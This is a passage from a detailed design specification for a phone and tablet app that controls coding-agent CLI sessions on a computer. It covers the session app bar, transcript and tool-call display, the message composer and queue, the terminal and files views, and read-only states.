    a tag has **no edge and no fill** (DEC-190: a bordered pill read as a button); the diff is a green and a red figure. Pull request status, each with a glyph, colour token and words: open (green), draft (grey, its own glyph), review required (yellow), approved
    (green), changes requested (red), merged (purple), closed (red). No branch and no pull request where the folder is not a repository or the branch is unknown;
    an unknown status or a number below 1 draws no tag. **Narrow**, by what fits: the pull request goes first, then "wtree", then the branch keeps its glyph; the
    folder is cut and the diff always stays. The tags are not buttons (their 16 dp cannot be a 48 dp target): the facts and their words are in ⋮ › Details.
  - **No context figure in the header** (DEC-166): the composer's context pie is the one place.
  - **Version drift** (SC-68; moved by owner feedback 2026-12-22, OF6): **no banner and no icon in the bar** (the `warning` icon after the title is
    removed in every preset). When the computer's `claude` is newer than tested, the ⋮ menu starts with the row **Newer claude version**
    (warning-tone icon, then a separator); it opens the same small popover "claude 2.6.0 is newer than tested (≤ 2.5.x). Chat may miss
    details; Terminal always works." + **Open Terminal**, anchored at the ⋮ button. While the row is there the ⋮ button carries a **7 px dot**
    (`--fam-warning`, not the orange of Needs you; no icon). ⋮ › Details keeps the fact as a line "Version: claude 2.6.0 · newer than tested (≤ 2.5.x)"
    (just "claude 2.4.1" without drift). Without drift neither the row nor the dot exists.
  - **Terminal toggle** `[>_]` (`terminal`, Ctrl+`): a pressed / unpressed icon toggle at every size, never swapped for
    another glyph (`comment-discussion` is reserved for the "In Visual Studio Code" node). < 840 dp: swaps main between
    Chat and Terminal. ≥ 840 dp: opens or closes the Terminal in the support pane when it fits (§0.2), else it replaces
    the chat.
  - **Files toggle** `[🗀]` (`files`, Ctrl+Shift+E): ≥ 840 dp opens Files in the support pane (Terminal and Files share
    the pane; the last one toggled wins). < 840 dp pushes Files full screen and Back returns to the chat. Below 400 dp
    width Files moves into ⋮, so the bar shows only Terminal and ⋮.
  - **Agents** (brief §30 supersedes the §15 K3 `pulse` toggle): there is no activity toggle in the app bar. SC-85 (the
    Agents panel, a centred popup modal) opens from the composer's agents chip, the working line's › and the Command menu row
    "Agents".
  - Toggle look: 32 dp icon button (36 dp visual with a 48 dp hit on touch per K5), active = `--fam-tint-accent`
    background and `aria-pressed="true"`; no labels; tooltip and accessible name carry them ("Terminal (Ctrl+`)",
    "Files (Ctrl+Shift+E)").
  - **⋮ menu** (it stands for the familiar-vscode header's right group: decisions, bookmark, approvals, new chat; its task list and chat history are not
    built on the phone, batches B5 and B4), in this order, each with an icon: [**Newer claude version** and a separator, only on drift (OF6)], [Files on compact widths,]
    Changes (SC-62), Recent output (SC-60), **Decisions** (SC-102), **Bookmarks** (SC-86, OF1), Approval history (SC-61), **New session here** (SC-14, the
    session's project), Details, **Add folder…** (OF8), **Move to current
    project** (only outside the current project; the list's own action, same name and rules), **Move to folder…** (same), then "Session actions…" which
    opens SC-19. Nothing else. **Details** (a dialog of facts) has **Worktree**, **Branch** and **Pull request** ("#42 · review required") rows after Folder where the folder and git line has them (H-14, US-193, US-196; none otherwise), and an **Approvals** row after State (H-01, US-183, DEC-157): "Watching. Approval cards
    from this session reach this phone.", or "Not watching. Approval cards from this session cannot reach this phone; answer them in Terminal." with a
    **Set up approvals** button (opens the consent sheet SC-08 for that computer), or "Not checked yet. Reading this computer’s settings." until the
    first read of the host. The ⋮ carries the small warning dot (the one of version drift) only when not watching, with the sentence as its
    accessible description; never for "not checked yet". A waiting card is the existing Needs you bar. **Add folder…** is disabled with its reason as hint when the session is not live here ("Continue the session first:
    adding a folder needs the running session."), open elsewhere ("Read-only here: this session is open elsewhere. Continue it here first.") or its
    computer is offline. Move items are disabled with the session menu's reasons ("It is working. Move it when it is idle."). **In the terminal view** (SC-16) the menu starts with Paste, Page up, Page down,
    Larger text and Smaller text, then a rule, then the items above.
  - The same session app bar component serves SC-15, SC-16 and SC-17 whenever they fill main, so the toggles never move.
    Old routes `session/:id/terminal` and `session/:id/files` still land in the same states.
  - The support pane has its own 48 dp header (from 840 dp): an icon, the title, and × — nothing else.
- **One-banner rule** (§0.6): only connection (SC-66), "Resumed on Studio desktop" (US-051) and offline / reconnecting /
  stale use the 32 dp banner. Read-only is not a banner: see the composer slot below.
- **Transcript** (virtualised list, tail first; one vertical scroller; column ≤ 720 dp; 12 px between blocks, 4 px between
  rows inside a group; no borders except an expanded input block and the focused group header (1 px accent); brief §24
  S5):
  - **User message**: a right-aligned bubble (8 px radius, `--fam-tint-accent`); attachment chips (thumbnail + "Image 1")
    sit inside the bubble above the text; each **sent image** is a tile above the text: a 56 dp thumbnail and the file name (one line, ellipsis),
    at least 48 dp tall, one tile per `[Image #N]` token whose picture is known (H-04, US-190, DEC-160); a message with pictures is ONE user record
    (image blocks first, then the text; tokens mean picture N from 1: the image blocks, else the trailing `@path` lines in order); **the bubble drops the
    trailing image `@path` lines and the `<pasted_content ...>` wrapper lines, the transcript itself is unchanged**; a token with no known picture or a missing
    file draws no tile and stays in the text; a tap opens SC-69 full screen (title = file name; pinch zoom, Back closes; "Mention in chat" is not offered for it); the timestamp is below the bubble, right-aligned, muted 11 px; "from computer"
    tag when typed at the computer (US-053); send state Sending · Queued · Sent · Not sent + Retry · "Will send when
    connected" offline (US-028). A muted `undo` (↶) icon button left of the bubble, 50 % opacity (100 % on hover or
    focus), opens the **message actions**: Rewind to here · Fork from here · Edit and resend · Copy, each with an icon
    (brief §24 S3, S5). With a pointer the row also shows on hover.
    - **Rewind to here** (US-139, US-160, DEC-193; the question of familiar-vscode): dialog "Rewind the conversation?" with the message (four lines
      shown), "This message and everything after it leave the conversation, 2 later messages of yours among them. They stay in the history as rewound,
      and the message returns to the box." and **What to restore**: **Conversation only** (chosen), **Code and conversation**, **Code only**; the two
      with code are off, "No file was changed from this message on.", when nothing can be restored, else the note says that shell changes are not
      undone. **Cancel** has focus. **Rewind** reads "Rewinding...", then later entries get the `rewound` state (grey ring), the composer is pre-filled
      with the message, and a row says what was restored; "Code only" leaves the conversation and the box alone. While a turn works the row (and Edit
      and resend) is off with "Stop the turn first"; a waiting card, no connection or a failed start stays in the dialog with its reason and **Open
      Terminal**, nothing changed.
    - **Fork from here**: creates a new session "Fork of <title>" with the transcript up to this message, opens it, puts
      the message text in the composer; the original is untouched; the new session appears in the sidebar.
    - **Edit and resend** = Rewind + edit.
  - **Assistant text**: plain paragraphs, no avatar and no bubble (the per-turn cat avatar is removed), line-height 1.5,
    inline code as chips; Markdown headings, lists, tables (they wrap; DEC-170); raw HTML shown as text; remote image URLs
    shown as text (US-021). Code blocks have the header of "Reading replies" (B3, replaces the brief §15 K7 overlay); highlighting uses `--fam-code-*`.
  - **Tool calls as a timeline** (brief §24 S1, S5; replaces K1): a group header of 28 dp that is a natural-language
    summary built from tool kinds in our words (read N files, edited N files, wrote N files, ran N commands, searched N
    times, fetched N pages, ran N agents, used N tools), e.g. "Read a file, ran 9 commands, used a tool ⌄", "Edited 2
    files, ran a command ⌄", "Searched 3 times ⌄"; a single tool call is one row in the same style ("Ran a command ›").
    While anything inside runs the header reads "N tool calls ›" and stays expanded with the live row. Groups of 3 or
    more consecutive calls collapse. Under the header, one thin vertical rule connects 8 px dots: green done, orange ring
    running, red failed, the needs-you yellow while the call waits for the person. **A call without a result while the session waits** (F-128, DEC-193) is
    not running: its row reads "Waiting for permission" ("Waiting for your answer" for a question or a plan), the header "Waiting to run 1 call" or the
    finished part and "· 1 waiting"; the group is open and has no Collapse row meanwhile, closed in Focus view. A header, a workflow row and the working
    line show **one ellipsis at most**: a part that does not fit whole leaves the line (its name keeps it), and only the title is ever cut. Each row: a muted tool name + a one-line description with an ellipsis; on the right the result
    size ("2 lines") or the duration, and ›. Tapping a row expands its input and output inline: mono, max 12 lines, then
    "Show all", in a bordered 4 px block with the full verbatim input; "Collapse ^" closes the group. Icons per tool
    (brief §15 K1): Read `file`, Edit `edit`, Write `new-file`, Bash `terminal`, Grep / Glob `search`, WebFetch `globe`,
    agent `hubot`, other `tools`.
  - **Agent rows** (brief §15 K2, §24 S5): `hubot` + agent label, muted right side "319.0k tokens · 2 tools · 20s"
    (tokens only when the seed has them), a spinner dot while it runs. Tap opens SC-85 at that agent.
  - diff block (unified, line numbers, word highlight, wrap toggle `word-wrap`; side-by-side only inside the diff of SC-62 /
    SC-35 at E/L; file name tap → SC-31 at the line; colours from the VS Code diff palette of the same theme),
  - image (thumbnail 160 dp → SC-69, M2),
  - **allow-list** (H-03, US-188, DEC-159): only user, assistant, compaction, tool, agent, diff, image, thinking, card and system records are drawn.
    Every other record type (titles, snapshots, queue operations, API requests, cost state, hooks, modes, links, and any type a later CLI adds) is
    **skipped silently** (no row, with or without a message; a run of skipped records may stay collapsed, the prototype draws nothing); a sidechain record is
    never drawn; a failure row is never hidden. A user or assistant record whose content cannot be read is **one muted "Unsupported item" row each** (`question`,
    no action), never collapsed with its neighbours. An assistant record is judged by its **first block**: text, thinking, redacted_thinking, tool_use,
    server_tool_use and mcp_tool_use are known; any other first-block type is "Unsupported item"; no block at all is skipped. A meta user record whose text is
    `[Image: source: <path>]` is not drawn. Aligned with familiar-vscode's rules of 2026-12-22. The reader is a shared-corpus function (proposal TE-196); the
    prototype draws the rule from demo data in "Explore caching" (seven Unsupported item rows).
  - **injected text** (H-03, US-189): text the CLI put into a user turn is never shown raw. A reminder, a local-command caveat and editor-context
    blocks are cut from the prompt (a prompt that held only those draws nothing); a **task notification** is one compact system line "Background
    task: {summary}"; a **slash command** record is "Ran /cmd args"; a **local command's output** is its first line and " …" when longer. Each is one
    muted system row (kind `note`, `info`). In a **tool result** a hidden-tag block is never deleted: it leaves the output and stays under the row
    as a collapsed **System note** (48 dp toggle, the block shown whole as inert text). Only closed blocks of a fixed tag list count; an unclosed tag
    or text that merely names a tag stays as typed,
  - system rows: compaction divider "Earlier messages were summarised", "Large
    item (1.2 MiB)" + Open (US-020.4); **follow rows** (H-05, US-191): "Moved to the new session" (`sync`) and "Now in {folder}" (`folder`); the old "Subagent · 7 steps" chip is replaced by the agent rows above (US-024
    drill-down is now in scope, brief §15),
  - cards inline: SC-24, SC-26, SC-27 summary card, SC-28.
- **Activity line** (while working, brief §15 K3, §24 S5-S6): the working line described in the R2 amendments
  ("Stretching… · 51s · thinking · 893 tokens · 2 agents ›"); its › opens SC-85 (Agents panel). The earlier "Working…"
  wording and the dot pair are replaced by the cat verbs and the three dots.
- **Floating scroll buttons** (brief §24 S4): two 36 dp round ghost buttons with elevation, bottom-right above the
  composer, stacked: `↓` jumps to the bottom, shown only when more than one screen from the bottom; `↑` scrolls to the
  start of the previous turn (the G6 tap-top behaviour, scroll only, loads earlier items only at the top), shown only when
  a previous turn exists above the viewport. Both hide while the composer is focused with the keyboard open at compact
  height. They replace the "Jump to latest" pill.
- **Quote** (brief §24 S2): selecting text in any transcript block (agent text, code, tool output), or long-press on
  touch, shows the selection menu next to the selection (H-11): **Copy**, **Quote** (`format_quote`) and **Ask about this**. Quote inserts the
  selection into the composer as a Markdown quote (`> line` per line, the caret on the next line, no blank line) on its own line and focuses the composer
  (`composer.insertQuote(text)`); Ask about this opens SC-99 with the quote in its input.
- **Nothing but a card to answer stands above the composer** (US-038.7, US-187.2, DEC-194): a request that is over (answered here or on the computer, timed
  out, no longer needed) leaves the chat, its call stays there as a tool row (allowed here: "Ran a command", done; refused: "Denied a command", red, "Denied" and the reason; answered on the
  computer or no longer needed: "Asked to run a command", a grey ring, "No result" or "Not needed"; timed out: the same words, red, "Timed out"), and its outcome is in
  the **Approvals** popup (SC-108), as is "No approvals needed in this mode". The outcome is announced once, politely. After an answer the focus goes to the
  message box, never to another card, and on touch the on-screen keyboard stays closed until the box is tapped. **Presses that answer nothing**
  (US-035.10; allow, deny, an option, submit): one that begins less than **500 ms** after a card arrived, moved or left, and the second tap of a double tap (the
  same place within 300 ms, or the system's double click with a mouse; nothing typed or chosen in between). A dropped press starts the 500 ms again, so steady
  tapping never answers a second card. A held Enter, Space, Escape or digit presses nothing on a card and types nothing into the message box until it is released; an
  Enter within 500 ms of an answered card leaves the draft in the box; a held Enter in the box sends nothing. The 500 ms also start when a screen opens, so a slow
  double tap on an inbox row does not answer the card that opens under the finger. A dropped press shows "Tap ignored: too quick. Check the card." for 4 s
  on the app bar of the card's screen (announced politely; taps go through it; no Snackbar, which would cover the answers of the lowest card). Acceptance: PD-05, PD-14, PD-15, PD-16, PD-22, PD-25.
- **`/compact` during a launch** (US-051.5): sent, or asked for in a menu, while a stopped session is being started, it is held as a queued compaction and runs after
  the turn; it never reaches the process as a message. Acceptance: PD-24.
- "Needs you" bar (US-135, LS-09; it floats with the dock, DEC-151, and counts in the bottom padding): when a pending card is off-screen, a 32 dp bar above the composer "Needs you:
  Allow `npm run build`?" + **Review** (scrolls to the card and focuses its first button). With a support pane open it stays
  in main. A **digest question never counts here**: it blocks nothing, so it is not a "Needs you" item, has no bar, no bell and no notification (§SC-15 Decision digest); while a card is pending the digest refuses taps and says so.
- **Composer** (brief §16 L, §25 T4, §32 AA; overrides §15 K6 and §8; clean room: our own icons and copy). **It floats over the bottom of the
  full-height transcript (owner requirement 2026-12-22, DEC-151, US-176): the box, its toolbar and status rows, the queue and the Needs-you
  bar are one dock that takes no layout space, and the transcript's bottom padding follows the dock's height in the frame it changes
  (multi-line text, the queue, the Shell state, the keyboard).** **Dock ceiling (H-08, US-176): the cards, queue, status rows and box together take
  at most 60 % of the window height, so the transcript keeps at least 40 % (a landscape phone, the on-screen keyboard); the part above the box scrolls
  inside itself, the box never shrinks. Not in tabletop, where the dock is the fixed lower half.** **Scroll rules (H-09, US-140, US-176): Send snaps
  to the end at once (so also under reduced motion); a reply arriving while the reader is away from the end does not move the view; opening or closing
  a row keeps it where it was on screen, also at the end of the list (the distance a closing row cannot scroll is added as space under the list until the
  reader scrolls) and when its content changes height late; a finished block arriving live fades in over 160 ms (120 to 200 ms; none under reduced
  motion), and a block taller than the visible band is read from its first line (the view stops at its top and "Jump to latest" shows).** One box (8 px
  radius, 1 px border; 2 px accent border on focus), text row on top, footer row inside the box. **Text area**: min height
  48 dp (one body-size line + 12 dp top and bottom padding), grows with content to 40 % of the view, then scrolls (the only
  scroller in the box); footer 36 dp; box side padding 12 dp; about 55 % text / 45 % footer when empty; the same on every
  size, and a phone with the keyboard open keeps it. **Footer order (§25 T4)**: `+` `/` context ring, agents, model · effort
  … Approvals, clock, mode, Stop / Send:
  ```
  ╭─────────────────────────────────────────────────────────────────╮
  │ Queue a message…                                                  │
  │ [+] [/] [·•· 2 agents] [Model · Effort] [✓2] [⏱ 4m] [🛡 Mode] [■] [⏲] [➤] │
  ╰─────────────────────────────────────────────────────────────────╯
  ```
  | Item | Behaviour |
  |---|---|
  | `+` | menu: Attach file, Attach photo (SC-72), Mention @ (SC-21), then after a separator **Previous prompts** (SC-104 in recall form, off in Shell state), **Side question** (SC-99, OF2) and **Shell command** (enters Shell state, §SC-15 Shell mode; disabled with its reason where Send is refused) |
  | `/` | the Command menu (SC-22), also by typing `/` at the start of the box and by Ctrl/Cmd+K with a keyboard |
  | context ring | A 16 px **pie** at every level (DEC-167): a 2 px ring and the same colour at 40 % clockwise from 12 o'clock for the share of the context window used; purple (`#8B6CF0` dark, `#6A45D9` light) at every level (DEC-190); from 80 % and from 95 % its name adds "The context is filling up" and "The context is almost full"; between 0 and 100 % the drawn wedge stays within 4 to 96 %; accessible name "Context 62 % used"; tap opens SC-88 (§25 T2); it follows the records of a running turn within 0.5 s (US-145.5). Seed: s01 62 %, s14 88 %, s05 31 %, s02 96 % |
  | agents chip | agent glyph + number on a phone (the running agents and background tasks while any runs, else all agents), from 840 dp "{n} agents, {m} running", or "{live} running" while a background task runs; accessible name "{n} agents, {m} running, {k} background task(s)" (H-10: the main agent is not counted; Running only on evidence, see SC-85); brand colour while any runs, muted otherwise, hidden when no agent ever ran and no task runs; opens SC-85; the **last item to overflow** (§30 #53) |
  | decisions chip | checklist glyph + count ("3"; `99+`; the word "waiting" from 840 dp) after the agents chip, visible only while a digest question waits (quiet "decided" while only unseen decisions stand, hidden at 0 and 0); a 7 px warning dot; opens SC-102 (owner request 2026-12-22, DEC-153; §SC-15 Decision digest) |
  | model · effort | e.g. "Opus 5.5 · Extra high" (seed data, the CLI-reported name; a value, shown when it fits); opens SC-23. A chosen effort level that the CLI has not taken yet reads "High, applying…", or "High, queued" while a card waits, the computer is not connected or no process runs the session (US-033.2, DEC-195) |
  | Approvals | `pass` glyph with the number of closed requests the popup has not shown yet; name "Approvals" or "Approvals, 2 new"; there only while the popup holds something (a closed request or the sentence of the mode); opens SC-108; the last item to move into the ⋮ (DEC-194) |
  | clock | **The prompt-cache clock** (H-02, US-164, DEC-146, DEC-156; sessions-16, demos s01, s05, s06, s09, s10, s15, s17); it replaces the elapsed run clock (the elapsed time stays in the working line). Chip: clock glyph and "4m"; cooling is emphasised; cold shows the glyph `circle-slash` and no number; accessible name "Prompt cache: 4 minutes left" / "Prompt cache: cold"; it is a button (description "Change the cache lifetime") that opens SC-105, also from the ⋮ when it has overflowed; it is the first item to overflow. While a turn works it shows the full lifetime of the last real reply's TTL ("60m" or "5m"; five minutes when unknown), warm, never cooling or cold; after the turn ends it counts down from the timestamp of the last real reply (an error reply of a failed or stopped turn does not count: the last real reply before it does); between turns as before; hidden when there is nothing to show (no counting reply, no cache tokens, a compaction, only error replies); cooling in the last fifth of the TTL, cold at 0. Entries carry `cache: {ttl: '1h'|'5m', tokens}` on real replies; a reply from a simulated turn gets a 5-minute one; error replies carry `error: true` and never count; the minutes refresh once a simulated minute and on every transcript change. |
  | mode | icon, plus the mode name only from 840 dp (#59); opens SC-64; Shift+Tab cycles the session's modes |
  | Send / Stop | Send is ghost and muted when disabled, filled accent when the draft has text; Stop is a filled danger square glyph in a ghost 32 dp button while working with an empty draft; with text, **Stop**, **Queue** and **Send** show. **Send** (and hardware Enter) writes into the running turn at once (DEC-164); **Queue** (outline button, clock glyph, name "Queue message", never in the ⋮; while it shows, `/` is the first item to overflow) holds the message and no key does. When nothing may be written into the session (a card waits, the session is starting, a compaction runs) Send is replaced by Queue and Enter holds |
  | box border | danger colour in bypass, accent colour in acceptEdits or auto, neutral otherwise |
  - Overflow (brief §25 T4, owner: the ⋮ "ada di textarea input user toolbar"): from 600 dp every item shows (values fit;
    labels only from 840 dp). When something does not fit, priority overflow moves, lowest priority first, **clock → model ·
    effort → ring → (mode word shortens) → decisions chip → `/` → Approvals** into a **vertical ⋮ inside the composer toolbar** (the same ⋮ glyph as the rest of the app, name
    "More actions"); the **agents chip never overflows**. Always visible: `+`, the agents chip (when present), mode (icon
    only when short), Send / Stop. The ⋮ menu lists the moved items with icons and their live values and appears only when
    something overflowed. The app-bar ⋮ is unrelated. Measured on mount and on resize (O(n), no per-frame work).
  - **Held messages** (DEC-164, US-184, US-194): they are the **last blocks of the transcript** (after the working line, never in the dock), right-aligned,
    dashed outline, oldest first, the full text, folded after 6 lines with **Show more / Show less**. Under each, on **one line**: what it waits for ("Queued") and three
    text buttons (32 dp, 48 dp touch area), **Send now**, **Edit**, **Remove**; a held `/compact` has "Compacts when this turn ends." and **Remove**. A screen reader hears "Queued message 1 of 2: <text>" and, on holding, "Message queued.".
    | State | What shows |
    |---|---|
    | queued | the block, "Queued" |
    | sent | the block leaves and the bubble arrives in one change (no fade, never both); the bubble reads Sending, then Sent; a failure "Not sent" + Retry |
    | flush | the oldest goes by itself once whatever held it is gone (turn over, card answered, session started, compaction ended or failed, reconnected), also while another screen is shown; the next waits for the next turn |
    | offline | "Will send when connected"; Send now off with "Not connected to <computer>."; Edit and Remove work |
    | card waiting | "Answer the card first." in place of "Queued"; Send now off; Edit and Remove work (they write nothing) |
    | starting, start failed / compacting | "Sends when the session starts." / "Compacting the conversation." in place of "Queued"; Send now off. The chat's own line above says once that it is starting or could not start |
    | read-only | no queue |
    A starting session holds a shell command and a decision-digest tap as well. In the footer the agents sentence shortens to its count (after the mode word) before anything is clipped.
    **Edit** opens a dialog "Edit queued message" (field, **Save**, **Cancel**; Save off for blank text). If the message goes out meanwhile: "This message
    was already sent.", no Save, the text stays selectable and copyable, the button reads **Close**. The composer draft is never touched. A `/compact` sent
    into a running turn is held like the Queue button. One record that joins several messages marks each delivered (host rule, US-194.4; not simulated).
  - Height: the text area and footer of the bullet above. Margins 8 px. Buttons follow §0.6. No status line except connection
    and Shell warnings; the queued hint is the working line. (The old "at most 84 dp idle" limit is dropped: §32 makes the
    box about 100 dp.)
  - Typing `@` or `/` still opens the pickers. Hardware Enter sends, Shift+Enter newline (setting swaps); on-screen Enter =
    newline. No message size limit (DEC-150, US-027.4): no counter and no "Message too long"; above 256 KiB the bubble shows
    "Sending 37 %" and **Cancel** (chunks of 64 KiB; Cancel keeps the text as "Not sent" + Retry); the queue has no count limit.
    A typed `/something` that is not a known command is sent as typed (US-027.14). Exactly `/exit` or `/quit` **detaches**
    (US-175): nothing is sent or queued, the draft is cleared and a system row reads "Detached. The session keeps running."
    A file or image dropped on the box opens Attach (SC-72) instead of being refused (US-138.3). Composer API: `composer.insertQuote(text)`.
  - **Prompt recall** (US-215, DEC-188). Hardware keyboard: **Up** on the first drawn line (wrapped lines counted) or in an empty
    box puts the previous message of this chat in the box, newest first, a message sent twice in a row once; **Down** on the last
    line goes back, and past the newest the unsent draft returns. Modifiers, composition, a later line, Shell state and no
    hardware keyboard leave the arrows to the box. Touch: a **long press on the empty box** or "Previous prompts" in `+` opens the
    list (SC-104); a tap puts the text in the box (after a draft, on a new paragraph) and **never sends**. A recalled text is not
    stored as the draft until it is edited. Text the app adds meanwhile (Quote, an answer button, a mention, a picture, a
    command) goes into the draft, which returns first. **Send or Queue of a recalled prompt drops the draft that waited behind
    it**, as familiar-vscode does.
  - **Chat history** (US-214): the first chat item of the ⋮, and from 600 dp a **Chat history** button (`history`) in the app bar
    of the chat view; SC-104.
  - **Focus view** (US-217, DEC-183; Command menu, hint "Collapse tool calls"): tool groups, diffs and thoughts are one-line
    headers, closed, also while a call runs; a tap opens one; off again the view is as before. Nothing is hidden.
  - **Your messages**: the time stands **above** the bubble; "Sent", tags and Retry stay below. Lines starting `>` draw as quote
    blocks; Quote puts the caret on the line under the quote.
  - **Replies line by line** (US-222, DEC-187; setting Settings › Sessions › Chat › **Show replies as they are written**, default
    on): the reply appears as plain lines, at most 40 steps however long it is, and the finished message replaces it; the turn
    ends after its last line; Stop keeps what is there.
  - **Opening** (US-220): a transcript being read shows nothing for 150 ms, then one 2 dp bar and "Loading this session...", after
    10 s also "This is taking longer than usual.". A new session shows "Starting the session..." and takes messages (held, sent
    once). A failed start replaces the bar with "Could not start the session." and **Retry**; typed text and held messages stay.
  - **Actions from elsewhere** (US-223): a session deleted or dismissed from anywhere shows "This session no longer exists", and
    its support pane and the sheets and viewers that name it close (never the app lock or a prompt that cannot be dismissed); its
    held messages are dropped (SC-56 says so); a restore opens the chat again.
  - **State word** (US-223.4): a job listed as working with no state and nothing busy reads "Idle" everywhere its icon is idle, and
    the composer treats it as idle.
  - **Read-only, attached elsewhere** (SC-18; brief §19 O3): no banner; the composer slot shows one 40 dp line `👁 Read-only ·
    attached in Terminal on Build box [Continue here]` instead of the composer.
  - Compact height: one text line plus the footer; context chips collapse to a count ("2 attached").
- Attach model (UX-33): opening never attaches; the first Send/Stop/Terminal attaches (subtle system row "Attached
  from this phone" shown once); idle 2 min → detaches silently (P-07).
- Layout: C full screen, no tabs; M full screen, column ≤ 720, support pane replaces chat unless both fit; E sidebar +
  main, support pane 70/30 only when both fit (§0.2); L sidebar 320 + main + support pane; CH the 40-44 dp app bar and a
  composer ≤ 40 % of the view (floating over the transcript, DEC-151); **TT (brief §21 P4)**: upper half the transcript; lower half the composer docked at the top of
  the lower half (24 dp below the fold, full pane width, 12 px margins), then the session's live activity filling the rest
  (SC-85's Now / Agents / Recent tools as compact rows); no floating centred card and no empty half; **BK** sidebar on the
  left screen, chat on the right, support pane replaces chat.
- States: loading (the cached tail instantly; without cache the quiet state above); empty "No messages yet" (new session before
  the first transcript write); error "Could not read this session's transcript" + Retry + Open Terminal; offline:
  cached tail, composer stays enabled with outbox ("Will send when connected"); reconnecting: one-line banner; stale: stamp;
  read-only (SC-18); deleted ("This session no longer exists" + **Go to Sessions**, UX-05); content.
- Keyboard: initial focus composer (not in read-only: then **Continue here**); PgUp/PgDn scroll; Ctrl+` Terminal, Ctrl+Shift+E
  Files, Ctrl+B sidebar, Shift+Tab next mode, Ctrl+. interrupt (M2); Esc closes the top overlay, then the support pane; with
  neither open and a hardware keyboard, Esc stops the current turn (brief §24 S5; this replaces the older "Esc never interrupts"). **No
  "Esc to stop" hint is drawn** (H-15, VS Code OD-14, owner taste "no extras"): the Stop button is the visible control, Esc a silent shortcut. Esc never approves a card.

**SC-16 · Session: Terminal · S · M1 · proto-chat**
- Brief §6, §7.1, §23 R5 (04:04: "ini kenapa harus ada garis lagi ya, udah jelas ini terminal view").
- Purpose: the 100 % fallback. Stories: US-041, US-042, US-043, US-137 (M2 beside chat); parity "Attach to Terminal",
  "Open Agent View in Terminal" (agent-view mode).
- Content: **full-bleed** fake terminal: no card border, frame or rails; fake programs print plain lines; the input is one
  `›` line; hints are dim output lines, not bordered regions. Monospace, 80×24 default, resizes columns to width (a
  "120 × 32" size badge for 1 s on resize), scrollback, **extra-keys row** (owner feedback 2026-12-22: 8 text keys that fit one row without
  scrolling: Esc, Tab, ⇧Tab, Ctrl, ↑ ↓ ← →; 28 dp buttons in a 29 dp row with the 48 dp hit area, no icons; hidden when the panel's "Hardware
  keyboard" toggle is on, LS-21); "Back to chat" chip when the switch was automatic.
  **The header's edit-count pill is not drawn in the terminal view's own bar; its counts sit on the Changes row of the menu (DEC-164).
  Icon budget (owner feedback 2026-12-22 "masih terlalu boros"; asserted per preset by C-041-T1): at most three icon buttons plus one overflow ⋮
  in the terminal view's chrome at every size** (compact: Back, Terminal toggle, ⋮; medium: Back, Terminal, Files, ⋮; from 840 dp the pane header:
  close ×, ⋮). The keys that left the row (Paste, Page up, Page down, Larger text Ctrl+=, Smaller text Ctrl+-) are the first items of that ⋮ menu
  (from 840 dp the pane's own ⋮, named "Terminal options", holds only them); the old zoom icons and the PgUp, PgDn and Paste keys are gone from the row.
  Extra-keys row 41 dp -> 29 dp: +12 dp of terminal in every preset that shows it at the bottom.
  Password prompt mode (US-042): when the fake output ends with "password:", the input row shows "Password mode: input
  hidden, not saved" and characters echo as nothing. Colours: `--fam-term-*`.
- Entry: the `[>_]` toggle in the session app bar (Ctrl+`), not a tab. Route `session/:id/terminal` lands here.
- Layout: C replaces the chat in main (the toggle stays pressed; pressing it again returns to the chat); M the same; E/L in
  the support pane beside the chat when both fit (Terminal minimum 560 dp), else replaces it; BK and TT replace it; TT
  output upper, extra keys and input lower; CH extra keys collapse to one row. The terminal's own scroll is its one
  scroller.
- States: loading "Attaching to session…"; error "Could not attach: the session is not running" + **Start it**;
  offline "Terminal needs a connection" (no cache); reconnecting overlay "Reconnecting… output paused"; content.
- Keyboard: with focus inside, all keys go to the fake PTY except Ctrl+Shift+<key>; Ctrl+= / Ctrl+- font size.
- No artificial limits (DEC-150): a paste is not capped (no 8,192-character or 2,048-per-line cut; control characters are still removed, US-027.2) and
  an unknown slash command is sent to the program as typed, never answered by the app with "Unknown command". The real Terminal sends every typed
  line to the PTY and the CLI answers. Exactly `/exit`, `/quit` and Ctrl+D on an **empty** prompt detach (US-175): the program shows "Detached.
  The session keeps running.", nothing is written to the PTY; Ctrl+D on a prompt with text does nothing. Checks C-041-3..5.

**SC-17 · Session: Files · S · M1 · proto-files**
- Brief §6, §7, §18 N1. Not a tab: the `[🗀]` Files toggle in the session app bar (Ctrl+Shift+E). Route `session/:id/files`
  lands here.
- Purpose: files of the session's folder (follows the session's cwd, UX-29). Stories: US-059.
- Content: SC-29 (the Explorer tree) embedded, rooted at the session cwd, with a note in ⋮ › Details when the cwd differs
  from the current project.
- Layout: C pushed full screen (Back returns to the chat); M the same or a side sheet; E/L in the support pane (Files
  minimum 320 dp, about 720 dp of main width), else it replaces the chat; the preview (SC-31) opens in main or replaces the
  pane. Ctrl+P = SC-30.

**SC-18 · Read-only: open in Visual Studio Code / attached elsewhere · Sh + banner · M1 · proto-chat**
- Purpose: stop forking a session that runs in a VS Code chat panel or is attached in a terminal. Stories: US-049,
  US-050.
- Brief §19 O3: **no banner**. The composer slot shows ONE 40 dp line instead of the composer: `👁 Read-only · attached in
  Terminal on Build box [Continue here]` (variant US-050, attached in a terminal) or `👁 Read-only · open in Visual Studio
  Code [How to continue here]` (US-049, with the explanation in the sheet below).
- **Continue here** (US-221, DEC-184, blocked on SPK-58 in the app): for a session held by a Visual Studio Code panel on a
  connected computer the button asks "Continue here?" · "The tab on <computer> closes." (plus "A turn is running there; it
  stops."; plus "Queued messages stay held until you send them." when there are any), Cancel focused; confirmed, the chat turns
  writable and **nothing is sent**: each held message reads "Held until you send it" and goes only on **Send now** (what is
  queued afterwards waits behind it). Where the tab cannot be closed (another window, a terminal
  attach, no connection) the sheet below shows and nothing changes.
- Sheet: 3 numbered steps ("On Studio desktop, close the chat tab of "Explore caching"." · "With Familiar for Visual
  Studio Code, it keeps running in Background." · "This screen switches to live within a few seconds.") + **Got it**.
  Content that was in the old banner text ("You can read here; to continue on this phone, close its chat tab there")
  moves into this sheet.
- Live switch: when the fake panel closes (script E.12), the line changes to "Now running in the background. You can
  continue here." for 4 s and the composer appears.
- Layout: C bottom sheet; M dialog; E/L the composer-slot line in main + side sheet.

**SC-13 · Trust this folder · Sh · M1 · proto-chat**
- Purpose: explain the workspace-trust question, then hand to Terminal. Stories: US-043, US-099.3.
- Content: "The computer asks whether you trust ~/labs/kite-cli. Answer it in the Terminal; you come back to the chat
  after." **Open Terminal** (primary), **Cancel**. After the fake answer "Yes, proceed" in SC-16 the app returns to
